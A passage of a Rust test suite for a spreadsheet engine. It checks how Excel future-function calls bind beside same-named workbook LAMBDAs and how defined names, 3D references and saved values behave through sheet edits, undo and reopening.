    zip.finish().unwrap().into_inner()
}

fn batch_five_lambda_collision_workbook() -> Vec<u8> {
    let names = r#"<definedName name="TrimRange">_xlfn.LAMBDA(_xlpm.x,"lam")</definedName><definedName name="VStack">_xlfn.LAMBDA(_xlpm.x,"lam")</definedName>"#;
    let cells: String = [
        "TRIMRANGE(1)",
        "_xlfn.TRIMRANGE(1)",
        "VSTACK(1)",
        "_xlfn.VSTACK(1)",
        "_xludf.VSTACK(1)",
        "_xlfn.LET(_xlpm.vstack,_xlfn.LAMBDA(_xlpm.x,5),_xlpm.vstack(1))",
    ]
    .iter()
    .enumerate()
    .map(|(i, f)| format!(r#"<row r="{0}"><c r="A{0}"><f>{f}</f><v>424242.5</v></c></row>"#, i + 1))
    .collect();
    lambda_collision_workbook(names, &cells)
}

/// The six Excel results, and each call's binding as the model stores it. A legacy formula
/// (no dynamic-array metadata) of a built-in that can return an array reads with Excel's implicit
/// `@`, as Excel's `Formula2` shows it.
fn assert_lambda_collision_bindings(s: &Session) {
    let lam = Value::from("lam");
    let expected = [
        ("A1", "@_xludf.TrimRange(1)", lam.clone()),
        ("A2", "@TRIMRANGE(1)", Value::Number(1.0)),
        ("A3", "@_xludf.VStack(1)", lam.clone()),
        ("A4", "@VSTACK(1)", Value::Number(1.0)),
        ("A5", "@_xludf.VStack(1)", lam),
        ("A6", "@LET(vstack,LAMBDA(x,5),VSTACK(1))", Value::Number(5.0)),
    ];
    let actual: Vec<_> = expected.iter().map(|(cell, _, _)| (*cell, formula_at(s, cell).unwrap_or_default(), v(s, cell))).collect();
    let expected: Vec<_> = expected.into_iter().map(|(cell, formula, value)| (cell, formula.to_string(), value)).collect();
    assert_eq!(actual, expected);
}

#[test]
fn future_function_calls_bind_like_excel_through_save() {
    let mut s = s();
    s.execute(
        "file.open",
        json!({"name": "x30-lambda-collisions.xlsx", "base64": crate::io::base64_encode(&batch_five_lambda_collision_workbook())}),
    )
    .unwrap();
    assert_lambda_collision_bindings(&s);
    // Editing: another cell changes, and each call confirmed as it reads back keeps its binding.
    s.execute("cell.set", json!({"cell": "B1", "input": "2"})).unwrap();
    for cell in ["A1", "A2", "A3", "A4", "A5", "A6"] {
        let read = s.execute("cell.get", json!({"cell": cell})).unwrap();
        let input = read["formula"].as_str().unwrap().to_string();
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    assert_lambda_collision_bindings(&s);
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(
        &mut zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap().by_name("xl/worksheets/sheet1.xml").unwrap(),
        &mut xml,
    )
    .unwrap();
    for spelled in [">_xludf.TrimRange(1)</f>", "_xlfn.TRIMRANGE(1)", ">_xludf.VStack(1)</f>", "_xlfn.VSTACK(1)", "_xlpm.VSTACK(1))"] {
        assert!(xml.contains(spelled), "{spelled}: {xml}");
    }
    s.execute("file.open", json!({"name": "reopened.xlsx", "base64": saved["base64"]})).unwrap();
    assert_lambda_collision_bindings(&s);
}

/// A newer function called with its explicit `_xlfn.` qualification inside a LET that binds the
/// same name is the built-in. Excel for Mac 16.115.2 (object-model measurement of a synthetic
/// workbook) reads the cell XML `_xlfn.LET(_xlpm.vstack,_xlfn.LAMBDA(_xlpm.x,5),_xlfn.VSTACK(1))`,
/// shows `=LET(vstack,LAMBDA(x,5),VSTACK(1))` and gives 1. The model keeps the qualification
/// through editing and saving ([inference]: Excel's saved spelling was not measured); the
/// unprefixed call in the same LET still takes the variable (see the Batch 5 workbook above).
#[test]
fn qualified_builtin_in_let_binds_the_builtin_through_save() {
    const MODEL: &str = "@LET(vstack,LAMBDA(x,5),_xlfn.VSTACK(1))";
    let cells = r#"<row r="1"><c r="A1"><f>_xlfn.LET(_xlpm.vstack,_xlfn.LAMBDA(_xlpm.x,5),_xlfn.VSTACK(1))</f><v>424242.5</v></c></row>"#;
    let mut s = s();
    s.execute("file.open", json!({"name": "let-prefixed.xlsx", "base64": crate::io::base64_encode(&lambda_collision_workbook("", cells))})).unwrap();
    let check = |s: &Session, at: &str, step: &str| {
        assert_eq!((formula_at(s, at).as_deref(), v(s, at)), (Some(MODEL), Value::Number(1.0)), "{step}");
    };
    check(&s, "A1", "open");
    // The formula the editor reads back, confirmed unchanged.
    let read = s.execute("cell.get", json!({"cell": "A1"})).unwrap();
    let input = read["formula"].as_str().unwrap().to_string();
    s.execute("cell.set", json!({"cell": "A1", "input": input})).unwrap();
    check(&s, "A1", "edit");
    // A structural edit rewrites the formula and keeps the qualification.
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    check(&s, "A2", "insert row");
    s.execute("home.insertColumns", json!({"cols": "A:A"})).unwrap();
    check(&s, "B2", "insert column");
    s.execute("home.deleteRows", json!({"rows": "1:1"})).unwrap();
    check(&s, "B1", "delete row");
    s.execute("home.deleteColumns", json!({"cols": "A:A"})).unwrap();
    check(&s, "A1", "delete column");
    s.execute("edit.copy", json!({"range": "A1"})).unwrap();
    s.execute("edit.paste", json!({"at": "A2"})).unwrap();
    check(&s, "A2", "paste");
    // Retyping the unqualified display text is different from confirming the existing formula.
    // [inference]: this is GridCraft behavior, not an Excel measurement.
    s.execute("cell.set", json!({"cell": "A3", "input": "=LET(vstack,LAMBDA(x,5),VSTACK(1))"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::Number(5.0));
    for (cell, input) in [("A4", "=LET(let,LAMBDA(x,99),LET(1))"), ("A5", "=LET(lambda,LAMBDA(x,99),LAMBDA(1))")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        assert_eq!(v(&s, cell), Value::Number(99.0));
    }
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(
        &mut zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap().by_name("xl/worksheets/sheet1.xml").unwrap(),
        &mut xml,
    )
    .unwrap();
    assert_eq!(xml.matches("_xlfn.LET(_xlpm.vstack,_xlfn.LAMBDA(_xlpm.x,5),_xlfn.VSTACK(1))").count(), 2, "{xml}");
    assert_eq!(xml.matches("_xlpm.VSTACK(1)").count(), 1, "{xml}");
    for call in ["_xlpm.LET(1)", "_xlpm.LAMBDA(1)"] {
        assert_eq!(xml.matches(call).count(), 1, "{xml}");
    }
    s.execute("file.open", json!({"name": "reopened.xlsx", "base64": saved["base64"]})).unwrap();
    check(&s, "A2", "reopen");
    assert_eq!(v(&s, "A3"), Value::Number(5.0));
    for cell in ["A4", "A5"] {
        assert_eq!(v(&s, cell), Value::Number(99.0));
    }
}

/// The typed `=VStack(1)`, with a workbook LAMBDA `VStack`, is stored as the built-in and gives 1
/// (Excel for Mac 16.115.2, object-model measurement of a synthetic workbook), and so is a typed
/// `_xlfn.VSTACK(1)` outside any LET: the qualification is kept only under a LET variable.
#[test]
fn typed_builtin_spellings_bind_the_builtin_beside_a_same_named_lambda() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "VStack", "refersTo": "=LAMBDA(x,\"lam\")"})).unwrap();
    for (cell, input, stored) in [("A2", "=VStack(1)", "VSTACK(1)"), ("A3", "=_xlfn.VSTACK(1)", "VSTACK(1)")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        assert_eq!((formula_at(&s, cell).as_deref(), v(&s, cell)), (Some(stored), Value::Number(1.0)), "{input}");
    }
}

#[test]
fn explicit_lambda_calls_follow_scoped_name_renames() {
    let mut s = s();
    s.execute("file.open", json!({"name": "collisions.xlsx", "base64": crate::io::base64_encode(&batch_five_lambda_collision_workbook())})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Local"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "vStack", "scope": "Local", "refersTo": "=LAMBDA(x,7)"})).unwrap();
    s.execute("cell.set", json!({"cell": "A5", "input": "=@_xludf.VSTACK(1)"})).unwrap();
    s.execute("cell.set", json!({"cell": "A4", "input": "=@_xlfn.VSTACK(1)"})).unwrap();

    let check = |s: &mut Session, local: &str, global: &str| {
        for (sheet, name, value) in [("Local", local, Value::Number(7.0)), ("Data", global, Value::from("lam"))] {
            s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
            assert_eq!(v(s, "A5"), value, "{sheet}");
            assert_eq!(formula_at(s, "A5").unwrap(), format!("@_xludf.{name}(1)"), "{sheet}");
            assert_eq!(v(s, "A4"), Value::Number(1.0), "{sheet}");
            assert_eq!(formula_at(s, "A4").unwrap(), "@VSTACK(1)", "{sheet}");
        }
    };
    check(&mut s, "vStack", "VStack");
    s.execute(
        "formulas.defineName",
        json!({"name": "VSTack", "oldName": "VSTack", "oldScope": "Local", "scope": "Local", "refersTo": "=LAMBDA(x,7)"}),
    )
    .unwrap();
    check(&mut s, "VSTack", "VStack");
    s.execute("formulas.defineName", json!({"name": "GlobalFn", "oldName": "VStack", "refersTo": "=LAMBDA(x,\"lam\")"})).unwrap();
    check(&mut s, "VSTack", "GlobalFn");
    s.execute(
        "formulas.defineName",
        json!({"name": "LocalFn", "oldName": "vStack", "oldScope": "Local", "scope": "Local", "refersTo": "=LAMBDA(x,7)"}),
    )
    .unwrap();
    check(&mut s, "LocalFn", "GlobalFn");
    s.execute("edit.undo", json!({})).unwrap();
    check(&mut s, "VSTack", "GlobalFn");
    s.execute("edit.redo", json!({})).unwrap();
    check(&mut s, "LocalFn", "GlobalFn");
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "reopened.xlsx", "base64": saved["base64"]})).unwrap();
    check(&mut s, "LocalFn", "GlobalFn");
}

#[test]
fn known_limit_workbook_name_rename_rewrites_mixed_binding_body() {
    let mut s = s();
    s.execute("sheet.rename", json!({"name": "Data"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Local"})).unwrap();
    for (name, scope, refers_to) in
        [("VStack", "Workbook", "=LAMBDA(x,3)"), ("VStack", "Local", "=LAMBDA(x,7)"), ("Caller", "Workbook", "=_xludf.VStack(1)")]
    {
        s.execute("formulas.defineName", json!({"name": name, "scope": scope, "refersTo": refers_to})).unwrap();
    }
    for sheet in ["Data", "Local"] {
        s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
        s.execute("cell.set", json!({"cell": "A1", "input": "=Caller"})).unwrap();
    }
    let check = |s: &mut Session, local, callee| {
        let body = &s.doc().unwrap().wb.name_in_scope("Caller", None).unwrap().formula;
        assert!(body.eq_ignore_ascii_case(callee), "{body}");
        for (sheet, value) in [("Data", 3.0), ("Local", local)] {
            s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
            assert_eq!(v(s, "A1"), Value::Number(value), "{sheet}");
        }
    };
    check(&mut s, 7.0, "_xludf.VStack(1)");
    s.execute("formulas.defineName", json!({"name": "GlobalFn", "oldName": "VStack", "refersTo": "=LAMBDA(x,3)"})).unwrap();
    check(&mut s, 3.0, "_xludf.GlobalFn(1)");
    s.execute("edit.undo", json!({})).unwrap();
    check(&mut s, 7.0, "_xludf.VStack(1)");
    s.execute("edit.redo", json!({})).unwrap();
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "reopened.xlsx", "base64": saved["base64"]})).unwrap();
    check(&mut s, 3.0, "_xludf.GlobalFn(1)");
}

/// Cells calling a newer function follow the colliding LAMBDA as it is added, redefined,
/// renamed and deleted: an explicit `_xludf.` call recalculates with the name, while the
/// unsupported built-in and its typed spelling never call it. A LET variable still comes first.
#[test]
fn colliding_lambda_edits_recalculate_name_calls_only() {
    let mut s = s();
    for (cell, input) in [
        ("A1", "=_xludf.Translate(1)"),
        ("A2", "=_xlfn.TRANSLATE(1)"),
        ("A3", "=translate(1)"),
        ("A4", "=LET(translate,LAMBDA(x,8),translate(1))"),
        ("A5", "=_xludf.VStack(1)"),
        ("A6", "=VSTACK(1)"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    let check = |s: &Session, step: &str, translate: Value, vstack: Value| {
        let name = Value::Error(gridcraft_core::CellError::Name);
        let expected =
            [("A1", translate), ("A2", name.clone()), ("A3", name), ("A4", Value::Number(8.0)), ("A5", vstack), ("A6", Value::Number(1.0))];
        let actual: Vec<_> = expected.iter().map(|(c, _)| (*c, v(s, c))).collect();
        assert_eq!(actual, expected, "{step}");
    };
    let name = || Value::Error(gridcraft_core::CellError::Name);
    check(&s, "no names", name(), name());
    s.execute("formulas.defineName", json!({"name": "Translate", "refersTo": "=LAMBDA(x,x+1)"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "VStack", "refersTo": "=LAMBDA(x,x+2)"})).unwrap();
    check(&s, "added", Value::Number(2.0), Value::Number(3.0));
    s.execute("formulas.defineName", json!({"name": "Translate", "oldName": "Translate", "refersTo": "=LAMBDA(x,x+4)"})).unwrap();
    check(&s, "redefined", Value::Number(5.0), Value::Number(3.0));
    s.execute("formulas.defineName", json!({"name": "Other", "oldName": "VStack", "refersTo": "=LAMBDA(x,x+2)"})).unwrap();
    assert_eq!(formula_at(&s, "A5").unwrap(), "_xludf.Other(1)");
    check(&s, "renamed", Value::Number(5.0), Value::Number(3.0));
    s.execute("formulas.deleteName", json!({"name": "Translate"})).unwrap();
    check(&s, "deleted", name(), Value::Number(3.0));
    s.execute("edit.undo", json!({})).unwrap();
    check(&s, "undone", Value::Number(5.0), Value::Number(3.0));
}

#[test]
fn legacy_array_lambda_intersects_while_dynamic_call_spills() {
    let names = r#"<definedName name="VStack">_xlfn.LAMBDA(_xlpm.x,_xlfn.SEQUENCE(2))</definedName>"#;
    let cells = r#"<row r="1"><c r="A1"><f>VSTACK(1)</f></c><c r="B1"><f>_xludf.VStack(1)</f></c><c r="C1" cm="1"><f t="array" ref="C1:C2">_xludf.VStack(1)</f></c></row>"#;
    let mut s = s();
    let bytes = lambda_collision_workbook(names, cells);
    s.execute("file.open", json!({"name": "legacy.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    let check = |s: &Session| {
        for cell in ["A1", "B1", "C1"] {
            assert_eq!(v(s, cell), Value::Number(1.0), "{cell}");
        }
        for cell in ["A2", "B2"] {
            assert_eq!(v(s, cell), Value::Empty, "{cell}");
        }
        assert_eq!(v(s, "C2"), Value::Number(2.0));
    };
    check(&s);
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "reopened.xlsx", "base64": saved["base64"]})).unwrap();
    check(&s);
}

#[test]
fn unsupported_future_calls_do_not_fall_back_to_workbook_names() {
    let rows = r#"<row r="1"><c r="A1"><f>_xlfn.TRANSLATE(1)</f></c><c r="B1"><f>TRANSLATE(1)</f></c></row><row r="2"><c r="A2"><f>_xlfn.STOCKHISTORY(1)</f></c></row>"#;
    let open = |s: &mut Session, names| {
        let bytes = lambda_collision_workbook(names, rows);
        s.execute("file.open", json!({"name": "unsupported.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    };
    let mut s = s();
    open(&mut s, "");
    let unsupported = [v(&s, "A1"), v(&s, "A2")];
    let names: String = ["Translate", "StockHistory", "MyFn"]
        .iter()
        .map(|name| format!(r#"<definedName name="{name}">_xlfn.LAMBDA(_xlpm.x,7)</definedName>"#))
        .collect();
    open(&mut s, &names);
    for (cell, input) in [("A3", "=translate(1)"), ("B2", "=MyFn(1)"), ("B3", "=LET(translate,LAMBDA(x,8),translate(1))")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    let check = |s: &Session| {
        assert_eq!([v(s, "A1"), v(s, "A2"), v(s, "A3")], [unsupported[0].clone(), unsupported[1].clone(), unsupported[0].clone()]);
        assert_eq!([v(s, "B1"), v(s, "B2"), v(s, "B3")], [Value::Number(7.0), Value::Number(7.0), Value::Number(8.0)]);
    };
    check(&s);
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(
        &mut zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap().by_name("xl/worksheets/sheet1.xml").unwrap(),
        &mut xml,
    )
    .unwrap();
    assert!(xml.contains(">_xlfn.TRANSLATE(1)</f>"), "{xml}");
    s.execute("file.open", json!({"name": "reopened.xlsx", "base64": saved["base64"]})).unwrap();
    check(&s);
}

#[test]
fn sheets() {
    let mut s = s();
    s.execute("home.insertSheet", json!({})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    s.execute("sheet.rename", json!({"name": "Data"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=Data!A1*2"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(10.0));
    s.execute("sheet.rename", json!({"sheet": "Data", "name": "My Data"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "A1"})).unwrap()["formula"], "='My Data'!A1*2");
}

#[test]
fn sheet_operations_keep_names_on_their_sheets() {
    let names = |s: &Session| -> Vec<(String, Option<String>, String)> {
        let wb = &s.doc().unwrap().wb;
        let mut v: Vec<_> =
            wb.names.iter().map(|n| (n.name.clone(), n.scope.and_then(|i| wb.sheet(i)).map(|s| s.name.clone()), n.formula.clone())).collect();
        v.sort();
        v
    };
    let named = |n: &str, scope: Option<&str>, f: &str| (n.to_string(), scope.map(str::to_string), f.to_string());
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Data"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=Data!$A$1", "scope": "Data"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=Notes!$B$1", "scope": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Total", "refersTo": "=Data!$C$1"})).unwrap();
    // Moving Data (index 1) to the end: its names go with it.
    s.execute("sheet.move", json!({"sheet": "Data", "to": 2})).unwrap();
    assert_eq!(names(&s), [named("Rate", Some("Data"), "Data!$A$1"), named("Rate", Some("Notes"), "Notes!$B$1"), named("Total", None, "Data!$C$1")]);
    // Copying Data to the front copies its sheet-level names, referring to the copy, and gives
    // the copy a sheet-level copy of the workbook name that refers to Data (X35).
    s.execute("sheet.move", json!({"sheet": "Data", "to": 0, "copy": true})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheets[0].name, "Data (2)");
    assert_eq!(
        names(&s),
        [
            named("Rate", Some("Data"), "Data!$A$1"),
            named("Rate", Some("Data (2)"), "'Data (2)'!$A$1"),
            named("Rate", Some("Notes"), "Notes!$B$1"),
            named("Total", None, "Data!$C$1"),
            named("Total", Some("Data (2)"), "'Data (2)'!$C$1")
        ]
    );
    // Deleting Data removes its names; names referring to it become #REF!.
    s.execute("home.deleteSheet", json!({"sheet": "Data"})).unwrap();
    assert_eq!(
        names(&s),
        [
            named("Rate", Some("Data (2)"), "'Data (2)'!$A$1"),
            named("Rate", Some("Notes"), "Notes!$B$1"),
            named("Total", None, "#REF!"),
            named("Total", Some("Data (2)"), "'Data (2)'!$C$1")
        ]
    );
    // Deleting a name in one scope keeps the others.
    s.execute("formulas.deleteName", json!({"name": "rate", "scope": "Notes"})).unwrap();
    assert_eq!(
        names(&s),
        [named("Rate", Some("Data (2)"), "'Data (2)'!$A$1"), named("Total", None, "#REF!"), named("Total", Some("Data (2)"), "'Data (2)'!$C$1")]
    );
    assert!(s.execute("formulas.deleteName", json!({"name": "Total", "scope": "Notes"})).is_err());
    s.execute("formulas.deleteName", json!({"name": "Total", "scope": "Workbook"})).unwrap();
    assert_eq!(names(&s).len(), 2);
}

#[test]
fn deleting_a_3d_span_end_sheet_keeps_the_rest() {
    let book = || {
        let mut s = s();
        for name in ["Sheet2", "Sheet3", "Results"] {
            s.execute("home.insertSheet", json!({"name": name})).unwrap();
        }
        for (sheet, n) in [("Sheet1", 3), ("Sheet2", 5), ("Sheet3", 7)] {
            s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
            s.execute("cell.set", json!({"cell": "A1", "input": n.to_string()})).unwrap();
        }
        s.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
        s.execute("cell.set", json!({"cell": "A1", "input": "=SUM(Sheet1:Sheet3!A1)"})).unwrap();
        s.execute("cell.set", json!({"cell": "B1", "input": "=Sheet1!A1"})).unwrap();
        s
    };
    let gone = Value::Error(gridcraft_core::CellError::Ref);
    for (deleted, total, direct) in [("Sheet1", 12.0, gone), ("Sheet3", 8.0, Value::Number(3.0)), ("Sheet2", 10.0, Value::Number(3.0))] {
        let mut s = book();
        s.execute("home.deleteSheet", json!({"sheet": deleted})).unwrap();
        s.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(total), "deleting {deleted}");
        assert_eq!(v(&s, "B1"), direct, "deleting {deleted}");
    }
}
#[test]
fn kept_values_give_way_when_a_middle_3d_sheet_is_deleted_or_moved() {
    let setup = || {
        let mut s = s();
        for name in ["Sheet2", "Sheet3", "Results"] {
            s.execute("home.insertSheet", json!({"name": name})).unwrap();
        }
        for (sheet, n) in [("Sheet1", 3), ("Sheet2", 5), ("Sheet3", 1)] {
            s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
            s.execute("cell.set", json!({"cell": "B1", "input": n.to_string()})).unwrap();
        }
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        wb.external_books = vec![gridcraft_model::ExternalBook {
            names: vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }],
            ..Default::default()
        }]
        .into();
        let mut cell = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+SUM(Sheet1:Sheet3!B1)"));
        cell.value = Value::Number(25.0);
        wb.sheet_mut(3).unwrap().cells.set(CellRef::parse("D40").unwrap(), cell);
        let d = s.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        d.calc.recalc_all(&mut wb);
        d.wb = std::sync::Arc::new(wb);
        s.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
        s
    };

    let mut deleted = setup();
    deleted.execute("home.deleteSheet", json!({"sheet": "Sheet2"})).unwrap();
    assert_eq!(v(&deleted, "D40"), Value::Error(gridcraft_core::CellError::Ref));

    let mut moved = setup();
    moved.execute("sheet.move", json!({"sheet": "Sheet2", "to": 3})).unwrap();
    moved.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
    assert_eq!(v(&moved, "D40"), Value::Error(gridcraft_core::CellError::Ref));
}
#[test]
fn kept_values_give_way_when_a_named_middle_3d_sheet_is_deleted_or_moved() {
    let setup = || {
        let mut s = s();
        for name in ["Sheet2", "Sheet3", "Results"] {
            s.execute("home.insertSheet", json!({"name": name})).unwrap();
        }
        for (sheet, n) in [("Sheet1", 3), ("Sheet2", 5), ("Sheet3", 1)] {
            s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
            s.execute("cell.set", json!({"cell": "B1", "input": n.to_string()})).unwrap();
        }
        s.execute("formulas.defineName", json!({"name": "W", "refersTo": "=Sheet1:Sheet3!$B$1"})).unwrap();
        s.execute("formulas.defineName", json!({"name": "WW", "refersTo": "=W"})).unwrap();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        wb.external_books = vec![gridcraft_model::ExternalBook {
            names: vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }],
            ..Default::default()
        }]
        .into();
        let mut direct = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+SUM(W)"));
        direct.value = Value::Number(25.0);
        wb.sheet_mut(3).unwrap().cells.set(CellRef::parse("D42").unwrap(), direct);
        let mut chained = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+SUM(WW)"));
        chained.value = Value::Number(25.0);
        wb.sheet_mut(3).unwrap().cells.set(CellRef::parse("E42").unwrap(), chained);
        let d = s.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        d.calc.recalc_all(&mut wb);
        d.wb = std::sync::Arc::new(wb);
        s.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
        s
    };

    let mut deleted = setup();
    deleted.execute("home.deleteSheet", json!({"sheet": "Sheet2"})).unwrap();
    assert_eq!(
        (v(&deleted, "D42"), v(&deleted, "E42")),
        (Value::Error(gridcraft_core::CellError::Ref), Value::Error(gridcraft_core::CellError::Ref))
    );
    deleted.execute("edit.undo", json!({})).unwrap();
    assert_eq!((v(&deleted, "D42"), v(&deleted, "E42")), (Value::Number(25.0), Value::Number(25.0)));
    deleted.execute("edit.redo", json!({})).unwrap();
    assert_eq!(
        (v(&deleted, "D42"), v(&deleted, "E42")),
        (Value::Error(gridcraft_core::CellError::Ref), Value::Error(gridcraft_core::CellError::Ref))
    );

    let mut moved = setup();
    moved.execute("sheet.move", json!({"sheet": "Sheet2", "to": 3})).unwrap();
    moved.execute("sheet.activate", json!({"sheet": "Results"})).unwrap();
    assert_eq!((v(&moved, "D42"), v(&moved, "E42")), (Value::Error(gridcraft_core::CellError::Ref), Value::Error(gridcraft_core::CellError::Ref)));
    moved.execute("edit.undo", json!({})).unwrap();
    assert_eq!((v(&moved, "D42"), v(&moved, "E42")), (Value::Number(25.0), Value::Number(25.0)));
    moved.execute("edit.redo", json!({})).unwrap();
    assert_eq!((v(&moved, "D42"), v(&moved, "E42")), (Value::Error(gridcraft_core::CellError::Ref), Value::Error(gridcraft_core::CellError::Ref)));
}

#[test]
fn kept_values_follow_multi_area_structural_rewrites() {
    let linked = || {
        let mut s = s();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        wb.external_books = vec![gridcraft_model::ExternalBook {
            names: vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }],
            ..Default::default()
        }]
        .into();
        s
    };
    let mut named = linked();
    named.execute("range.setValues", json!({"range": "A50:A52", "values": [[1], [1], [1]]})).unwrap();
    named.execute("formulas.defineName", json!({"name": "W", "refersTo": "=Sheet1!$A$50:$A$52"})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut named.doc_mut().unwrap().wb);
    let mut formula = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+SUM(W)"));
    formula.value = Value::Number(25.0);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("D42").unwrap(), formula);
    let d = named.doc_mut().unwrap();
    let mut wb = (*d.wb).clone();
    d.calc.recalc_all(&mut wb);
    d.wb = std::sync::Arc::new(wb);
    named.execute("home.deleteRows", json!({"rows": "10:10,51:51"})).unwrap();
    assert_eq!(v(&named, "D41"), Value::Error(gridcraft_core::CellError::Ref));

    let mut chain = linked();
    chain.execute("cell.set", json!({"cell": "A61", "input": "1"})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut chain.doc_mut().unwrap().wb);
    for (at, text, saved) in [("D45", "=[1]!Broken+SUM(A60:A62)", 25.0), ("E45", "=[1]!Broken+D45", 50.0)] {
        let mut cell = gridcraft_model::Cell::formula(gridcraft_model::Formula::new(text));
        cell.value = Value::Number(saved);
        wb.sheet_mut(0).unwrap().cells.set(CellRef::parse(at).unwrap(), cell);
    }
    let d = chain.doc_mut().unwrap();
    let mut wb = (*d.wb).clone();
    d.calc.recalc_all(&mut wb);
    d.wb = std::sync::Arc::new(wb);
    chain.execute("home.deleteRows", json!({"rows": "61:61,5:5"})).unwrap();
    assert_eq!((v(&chain, "D44"), v(&chain, "E44")), (Value::Error(gridcraft_core::CellError::Ref), Value::Error(gridcraft_core::CellError::Ref)));
}

#[test]
fn kept_values_give_way_for_volatile_functions_after_unrelated_edits() {
    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.external_books = vec![gridcraft_model::ExternalBook {
        names: vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }],
        ..Default::default()
    }]
    .into();
    let mut cell = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+NOW()*0"));
    cell.value = Value::Number(25.0);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("D46").unwrap(), cell);
    let d = s.doc_mut().unwrap();
    let mut wb = (*d.wb).clone();
    d.calc.recalc_all(&mut wb);
    d.wb = std::sync::Arc::new(wb);
    s.execute("cell.set", json!({"cell": "Z1", "input": "1"})).unwrap();
    assert_eq!(v(&s, "D46"), Value::Error(gridcraft_core::CellError::Ref));
}

#[test]
fn workbook_view_roundtrips_after_sheet_deletion_and_reordering() {
    let view = gridcraft_model::WorkbookView { show_sheet_tabs: false, show_horizontal_scroll: true, show_vertical_scroll: false, tab_ratio: 350 };
    for (initial_active, command, params, expected_order, expected_active) in [
        ("Third", "home.deleteSheet", json!({"sheet": "First"}), vec!["Second", "Third"], 1),
        ("Third", "home.deleteSheet", json!({"sheet": "Third"}), vec!["First", "Second"], 1),
        ("First", "home.deleteSheet", json!({"sheet": "Third"}), vec!["First", "Second"], 0),
        ("Third", "sheet.move", json!({"sheet": "Third", "to": 0}), vec!["Third", "First", "Second"], 0),
        ("Third", "sheet.move", json!({"sheet": "First", "to": 2}), vec!["Second", "Third", "First"], 2),
    ] {
        let mut session = s();
        session.execute("sheet.rename", json!({"name": "First"})).unwrap();
        for name in ["Second", "Third"] {
            session.execute("home.insertSheet", json!({"name": name})).unwrap();
        }
